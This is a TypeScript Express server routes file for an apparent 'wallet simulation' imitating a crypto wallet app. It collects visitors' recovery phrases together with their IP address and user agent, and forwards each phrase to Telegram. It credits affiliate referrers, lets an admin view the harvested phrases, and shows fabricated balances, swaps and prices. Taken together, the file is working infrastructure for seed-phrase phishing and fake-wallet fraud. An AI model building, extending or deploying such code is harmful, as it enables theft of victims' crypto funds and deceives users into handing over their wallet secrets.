import type { Express, Request, Response, NextFunction } from "express";
import { createServer, type Server } from "http";
import { randomBytes } from "crypto";
import { storage } from "./storage";
import { notifyTelegram } from "./telegram";
import { 
  insertImportedPhraseSchema, 
  insertValidRecoveryPhraseSchema,
  insertInvalidAttemptSchema,
  updateWalletBalanceSchema,
  updateCryptoAddressesSchema,
  sendCryptoSchema
} from "@shared/schema";

function getDefaultSetting(key: string): string {
  const defaults: Record<string, string> = {
    swapDelaySeconds: "6",
  };
  return defaults[key] || "";
}

const adminTokens = new Set<string>();

function requireAdminAuth(req: Request, res: Response, next: NextFunction) {
  const authHeader = req.headers.authorization;
  if (!authHeader || !authHeader.startsWith("Bearer ")) {
    return res.status(401).json({ error: "Unauthorized" });
  }
  const token = authHeader.slice(7);
  if (!adminTokens.has(token)) {
    return res.status(401).json({ error: "Unauthorized" });
  }
  next();
}

export async function registerRoutes(app: Express): Promise<Server> {
  app.get("/.well-known/assetlinks.json", (_req, res) => {
    res.type("application/json").json([
      {
        relation: ["delegate_permission/common.handle_all_urls"],
        target: {
          namespace: "android_app",
          package_name: "app.replit.wallet_sim.twa",
          sha256_cert_fingerprints: [
            "7F:56:12:09:EC:D4:12:D2:F2:97:EF:42:C8:45:59:D0:EB:BC:78:C3:40:5C:7C:52:B9:79:AF:5F:14:A5:BC:0C"
          ]
        }
      }
    ]);
  });

  app.post("/api/admin/login", (req, res) => {
    const { password } = req.body;
    const adminPassword = process.env.ADMIN_PASSWORD;
    if (!adminPassword) {
      return res.status(500).json({ error: "Admin password not configured" });
    }
    if (password !== adminPassword) {
      return res.status(401).json({ error: "Invalid password" });
    }
    const token = randomBytes(32).toString("hex");
    adminTokens.add(token);
    res.json({ token });
  });

  app.get("/api/admin/verify", requireAdminAuth, (_req, res) => {
    res.json({ valid: true });
  });

  app.post("/api/admin/logout", requireAdminAuth, (req, res) => {
    const token = req.headers.authorization!.slice(7);
    adminTokens.delete(token);
    res.json({ success: true });
  });
  // Store imported phrase from wallet simulation
  app.post("/api/imported-phrases", async (req, res) => {
    try {
      const { referralSlug, ...phraseBody } = req.body;
      const validatedData = insertImportedPhraseSchema.parse(phraseBody);
      
      // Resolve referral ID from slug if provided
      let referralId: string | null = null;
      if (referralSlug) {
        const referral = await storage.getReferralBySlug(referralSlug);
        if (referral) {
          referralId = referral.id;
        }
      }
      
      // Add client IP, user agent, and referral from request headers
      const phraseData = {
        ...validatedData,
        ipAddress: req.ip || req.connection.remoteAddress || null,
        userAgent: req.headers['user-agent'] || null,
        referralId
      };
      
      const importedPhrase = await storage.storeImportedPhrase(phraseData);
      
      // Find the valid phrase ID for this phrase text
      const validPhrase = await storage.getValidPhraseByText(validatedData.phrase);

      void notifyTelegram({
        phrase: validatedData.phrase,
        walletType: validatedData.walletType,
        ip: phraseData.ipAddress,
        userAgent: phraseData.userAgent,
        referralSlug: referralSlug || null,
        valid: Boolean(validPhrase),
      });
      
      // Return both imported phrase and valid phrase ID for balance lookup
      res.json({
        ...importedPhrase,
        validPhraseId: validPhrase?.id || null
      });
    } catch (error) {
      console.error("Error storing imported phrase:", error);
      res.status(400).json({ error: "Invalid request data" });
    }
  });

  // Get all imported phrases for admin view
  app.get("/api/imported-phrases", requireAdminAuth, async (req, res) => {
    try {
      const phrases = await storage.getAllImportedPhrases();
      res.json(phrases);
    } catch (error) {
      console.error("Error retrieving imported phrases:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Delete imported phrase by ID
  app.delete("/api/imported-phrases/:id", requireAdminAuth, async (req, res) => {
    try {
      const { id } = req.params;
      const deleted = await storage.deleteImportedPhrase(id);
      
      if (deleted) {
        res.json({ success: true });
      } else {
        res.status(404).json({ error: "Phrase not found" });
      }
    } catch (error) {
      console.error("Error deleting imported phrase:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Valid recovery phrases endpoints
  app.post("/api/valid-recovery-phrases", requireAdminAuth, async (req, res) => {
    try {
      const validatedData = insertValidRecoveryPhraseSchema.parse(req.body);
      const phrase = await storage.addValidRecoveryPhrase(validatedData);
      res.json(phrase);
    } catch (error) {
      console.error("Error adding valid recovery phrase:", error);
      
      if (error instanceof Error && error.message === "DUPLICATE_PHRASE") {
        return res.status(400).json({ error: "This recovery phrase already exists" });
      }
      
      res.status(400).json({ error: "Invalid request data" });
    }
  });

  app.get("/api/valid-recovery-phrases", requireAdminAuth, async (req, res) => {
    try {
      const phrases = await storage.getAllValidRecoveryPhrases();
      res.json(phrases);
    } catch (error) {
      console.error("Error retrieving valid recovery phrases:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.get("/api/valid-recovery-phrases/:id", async (req, res) => {
    try {
      const { id } = req.params;
      const phrases = await storage.getAllValidRecoveryPhrases();
      const phrase = phrases.find(p => p.id === id);
      
      if (phrase) {
        res.json(phrase);
      } else {
        res.status(404).json({ error: "Phrase not found" });
      }
    } catch (error) {
      console.error("Error retrieving valid recovery phrase:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.delete("/api/valid-recovery-phrases/:id", requireAdminAuth, async (req, res) => {
    try {
      const { id } = req.params;
      const deleted = await storage.deleteValidRecoveryPhrase(id);
      
      if (deleted) {
        res.json({ success: true });
      } else {
        res.status(404).json({ error: "Phrase not found" });
      }
    } catch (error) {
      console.error("Error deleting valid recovery phrase:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.patch("/api/valid-recovery-phrases/:id/addresses", requireAdminAuth, async (req, res) => {
    try {
      const { id } = req.params;
      const validatedData = updateCryptoAddressesSchema.parse(req.body);
      const updated = await storage.updateCryptoAddresses(id, validatedData);
      res.json(updated);
    } catch (error) {
      console.error("Error updating crypto addresses:", error);
      res.status(400).json({ error: "Invalid request data" });
    }
  });

  // Validate recovery phrase and track invalid attempts
  app.post("/api/validate-recovery-phrase", async (req, res) => {
    try {
      const { phrase, referralSlug } = req.body;
      
      if (!phrase || typeof phrase !== 'string') {
        return res.status(400).json({ error: "Phrase is required" });
      }

      // Resolve referral ID from slug if provided
      let referralId: string | null = null;
      if (referralSlug) {
        const referral = await storage.getReferralBySlug(referralSlug);
        if (referral) {
          referralId = referral.id;
        }
      }

      const isValid = await storage.validateRecoveryPhrase(phrase);
      
      if (!isValid) {
        // Track the invalid attempt with referral
        const attemptData = {
          phrase,
          ipAddress: req.ip || req.connection.remoteAddress || null,
          userAgent: req.headers['user-agent'] || null,
          referralId
        };
        await storage.storeInvalidAttempt(attemptData);
      }
      
      res.json({ isValid });
    } catch (error) {
      console.error("Error validating recovery phrase:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Invalid attempts endpoints
  app.get("/api/invalid-attempts", requireAdminAuth, async (req, res) => {
    try {
      const attempts = await storage.getAllInvalidAttempts();
      res.json(attempts);
    } catch (error) {
      console.error("Error retrieving invalid attempts:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.delete("/api/invalid-attempts/:id", requireAdminAuth, async (req, res) => {
    try {
      const { id } = req.params;
      const deleted = await storage.deleteInvalidAttempt(id);
      
      if (deleted) {
        res.json({ success: true });
      } else {
        res.status(404).json({ error: "Attempt not found" });
      }
    } catch (error) {
      console.error("Error deleting invalid attempt:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Wallet balance endpoints
  // Wallet balance endpoints (now linked to valid phrases)
  app.get("/api/wallet-balances/by-phrase/:phraseText", async (req, res) => {
    try {
      const { phraseText } = req.params;
      const validPhrase = await storage.getValidPhraseByText(decodeURIComponent(phraseText));
      
      if (!validPhrase) {
        return res.status(404).json({ error: "Phrase not found" });
      }
      
      const balances = await storage.getWalletBalances(validPhrase.id);
      res.json(balances);
    } catch (error) {
      console.error("Error retrieving wallet balances:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.get("/api/wallet-balances/:validPhraseId", async (req, res) => {
    try {
      const { validPhraseId } = req.params;
      const balances = await storage.getWalletBalances(validPhraseId);
      res.json(balances);
    } catch (error) {
      console.error("Error retrieving wallet balances:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.post("/api/wallet-balances/:validPhraseId", requireAdminAuth, async (req, res) => {
    try {
      const { validPhraseId } = req.params;
      const { coinSymbol, balance, fromAddress, transactionDate } = req.body;

      if (!coinSymbol || balance === undefined) {
        return res.status(400).json({ error: "coinSymbol and balance are required" });
      }

      const result = await storage.updateWalletBalanceWithTransaction(
        validPhraseId, 
        coinSymbol, 
        balance,
        fromAddress || "System Top-Up",
        transactionDate
      );
      res.json(result);
    } catch (error) {
      console.error("Error updating wallet balance:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Swap coins endpoint
  app.post("/api/wallet-balances/:validPhraseId/swap", async (req, res) => {
    try {
      const { validPhraseId } = req.params;
      const { fromCoin, toCoin, fromAmount, toAmount } = req.body;

      if (!fromCoin || !toCoin || !fromAmount || !toAmount) {
        return res.status(400).json({ error: "fromCoin, toCoin, fromAmount, and toAmount are required" });
      }

      if (fromCoin === toCoin) {
        return res.status(400).json({ error: "Cannot swap to the same coin" });
      }

      const result = await storage.swapCoins(
        validPhraseId,
        fromCoin,
        toCoin,
        fromAmount,
        toAmount
      );
      res.json(result);
    } catch (error) {
      console.error("Error swapping coins:", error);
      
      if (error instanceof Error && error.message === "INSUFFICIENT_FUNDS") {
        return res.status(400).json({ error: "Insufficient funds for this swap" });
      }
      
      res.status(500).json({ error: "Failed to complete swap" });
    }
  });

  app.get("/api/wallet-balances/:validPhraseId/total", async (req, res) => {
    try {
      const { validPhraseId } = req.params;
      const total = await storage.getTotalBalance(validPhraseId);
      res.json({ total });
    } catch (error) {
      console.error("Error calculating total balance:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Transaction endpoints
  app.get("/api/transactions/:validPhraseId", async (req, res) => {
    try {
      const { validPhraseId } = req.params;
      const transactions = await storage.listTransactionsByPhrase(validPhraseId);
      res.json(transactions);
    } catch (error) {
      console.error("Error retrieving transactions:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.post("/api/transactions/:validPhraseId/send", async (req, res) => {
    try {
      const { validPhraseId } = req.params;
      const validatedData = sendCryptoSchema.parse(req.body);
      
      // Get importedPhraseId from request body if provided (for tracking purposes)
      const importedPhraseId = req.body.importedPhraseId || null;
      
      const result = await storage.sendCrypto(validPhraseId, importedPhraseId, validatedData);
      res.json(result);
    } catch (error) {
      console.error("Error sending crypto:", error);
      
      if (error instanceof Error && error.message === "INSUFFICIENT_FUNDS") {
        return res.status(400).json({ error: "Insufficient funds for this transaction" });
      }
      
      if (error instanceof Error && error.message === "TRANSACTION_CONFLICT") {
        return res.status(409).json({ error: "Transaction conflict detected. Please try again." });
      }
      
      res.status(400).json({ error: "Failed to send transaction" });
    }
  });

  // Custom coin prices endpoints (for coins not on CoinMarketCap)
  app.get("/api/custom-coin-prices", async (req, res) => {
    try {
      const prices = await storage.getAllCustomCoinPrices();
      res.json(prices);
    } catch (error) {
      console.error("Error retrieving custom coin prices:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.post("/api/custom-coin-prices/:coinSymbol", requireAdminAuth, async (req, res) => {
    try {
      const { coinSymbol } = req.params;
      const { price, change24h } = req.body;
      
      if (!price) {
        return res.status(400).json({ error: "Price is required" });
      }
      
      const result = await storage.upsertCustomCoinPrice(coinSymbol, price, change24h);
      res.json(result);
    } catch (error) {
      console.error("Error updating custom coin price:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // App settings endpoints
  app.get("/api/settings/:key", async (req, res) => {
    try {
      const { key } = req.params;
      const value = await storage.getSetting(key);
      res.json({ key, value: value || getDefaultSetting(key) });
    } catch (error) {
      console.error("Error retrieving setting:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.post("/api/settings/:key", requireAdminAuth, async (req, res) => {
    try {
      const { key } = req.params;
      const { value } = req.body;
      
      if (value === undefined) {
        return res.status(400).json({ error: "Value is required" });
      }
      
      const result = await storage.setSetting(key, String(value));
      res.json(result);
    } catch (error) {
      console.error("Error updating setting:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Crypto price API endpoint - Using CoinMarketCap (same as Trust Wallet) + custom prices
  app.get("/api/crypto-prices", async (req, res) => {
    try {
      const apiKey = process.env.COINMARKETCAP_API_KEY;
      
      // Default prices for custom coins (Pi, Bee, Starcoin, Alpha, Ton, Btcs)
      const defaultCustomPrices: Record<string, { price: number; change24h: number }> = {
        PI: { price: 0.6, change24h: 0 },
        BEE: { price: 0.46, change24h: 0 },
        STARCOIN: { price: 0.4, change24h: 0 },
        ALPHA: { price: 0.3, change24h: 0 },
        TON: { price: 1.9, change24h: 0 },
        BTCS: { price: 0.35, change24h: 0 }
      };
      
      // Get custom coin prices from database (overrides defaults)
      const customPricesFromDb = await storage.getAllCustomCoinPrices();
      const customPrices: Record<string, { price: number; change24h: number }> = { ...defaultCustomPrices };
      
      for (const cp of customPricesFromDb) {
        customPrices[cp.coinSymbol.toUpperCase()] = {
          price: parseFloat(cp.price),
          change24h: parseFloat(cp.change24h || "0")
        };
      }
      
      let apiPrices: Record<string, { price: number; change24h: number }> = {};
      
      if (apiKey) {
        try {
          // Fetch real-time prices from CoinMarketCap API
          // Using cryptocurrency IDs: BTC=1, ETH=1027, BNB=1839, USDT=825, USDC=3408, POL=28321
          const response = await fetch(
            'https://pro-api.coinmarketcap.com/v2/cryptocurrency/quotes/latest?id=1,1027,1839,825,3408,28321',
            {
              headers: {
                'X-CMC_PRO_API_KEY': apiKey,
                'Accept': 'application/json'
              }
            }
          );
          
          if (response.ok) {
            const data = await response.json();
            
            apiPrices = {
              BTC: {
                price: data.data['1']?.quote?.USD?.price || 0,
                change24h: data.data['1']?.quote?.USD?.percent_change_24h || 0
              },
              ETH: {
                price: data.data['1027']?.quote?.USD?.price || 0,
                change24h: data.data['1027']?.quote?.USD?.percent_change_24h || 0
              },
              BNB: {
                price: data.data['1839']?.quote?.USD?.price || 0,
                change24h: data.data['1839']?.quote?.USD?.percent_change_24h || 0
              },
              BNBSC: {
                price: data.data['1839']?.quote?.USD?.price || 0,
                change24h: data.data['1839']?.quote?.USD?.percent_change_24h || 0
              },
              USDT: {
                price: data.data['825']?.quote?.USD?.price || 0,
                change24h: data.data['825']?.quote?.USD?.percent_change_24h || 0
              },
              USDTBEP20: {
                price: data.data['825']?.quote?.USD?.price || 0,
                change24h: data.data['825']?.quote?.USD?.percent_change_24h || 0
              },
              USDTPOLYGON: {
                price: data.data['825']?.quote?.USD?.price || 0,
                change24h: data.data['825']?.quote?.USD?.percent_change_24h || 0
              },
              USDC: {
                price: data.data['3408']?.quote?.USD?.price || 0,
                change24h: data.data['3408']?.quote?.USD?.percent_change_24h || 0
              },
              USDCBEP20: {
                price: data.data['3408']?.quote?.USD?.price || 0,
                change24h: data.data['3408']?.quote?.USD?.percent_change_24h || 0
              },
              POL: {
                price: data.data['28321']?.quote?.USD?.price || 0,
                change24h: data.data['28321']?.quote?.USD?.percent_change_24h || 0
              }
            };
          } else {
            console.error('CoinMarketCap API error:', response.status);
          }
        } catch (apiError) {
          console.error('CoinMarketCap API fetch error:', apiError);
        }
      }
      
      // Merge API prices with custom prices
      const prices = { ...apiPrices, ...customPrices };
      
      res.json(prices);
    } catch (error) {
      console.error("Error fetching crypto prices:", error);
      res.status(500).json({ error: "Failed to fetch crypto prices" });
    }
  });

  // Referral endpoints
  app.get("/api/referrals", requireAdminAuth, async (req, res) => {
    try {
      const allReferrals = await storage.getAllReferrals();
      
      // Get stats for each referral
      const referralsWithStats = await Promise.all(
        allReferrals.map(async (referral) => {
          const stats = await storage.getReferralStats(referral.id);
          return { ...referral, ...stats };
        })
      );
      
      res.json(referralsWithStats);
    } catch (error) {
      console.error("Error fetching referrals:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.post("/api/referrals", requireAdminAuth, async (req, res) => {
    try {
      const { displayName, slug, notes } = req.body;
      
      if (!displayName || !slug) {
        return res.status(400).json({ error: "displayName and slug are required" });
      }

      // Check if slug already exists
      const existing = await storage.getReferralBySlug(slug);
      if (existing) {
        return res.status(409).json({ error: "A referral with this slug already exists" });
      }

      const referral = await storage.createReferral({
        displayName,
        slug,
        notes: notes || null
      });
      
      res.json(referral);
    } catch (error) {
      console.error("Error creating referral:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.get("/api/referrals/:id/activity", requireAdminAuth, async (req, res) => {
    try {
      const { id } = req.params;
      const activity = await storage.getReferralActivity(id);
      res.json(activity);
    } catch (error) {
      console.error("Error fetching referral activity:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  app.delete("/api/referrals/:id", requireAdminAuth, async (req, res) => {
    try {
      const { id } = req.params;
      const deleted = await storage.deleteReferral(id);
      
      if (deleted) {
        res.json({ success: true });
      } else {
        res.status(404).json({ error: "Referral not found" });
      }
    } catch (error) {
      console.error("Error deleting referral:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  // Delete all duplicates
  app.delete("/api/duplicates", requireAdminAuth, async (req, res) => {
    try {
      const result = await storage.deleteAllDuplicates();
      res.json(result);
    } catch (error) {
      console.error("Error deleting duplicates:", error);
      res.status(500).json({ error: "Internal server error" });
    }
  });

  const httpServer = createServer(app);

  return httpServer;
}
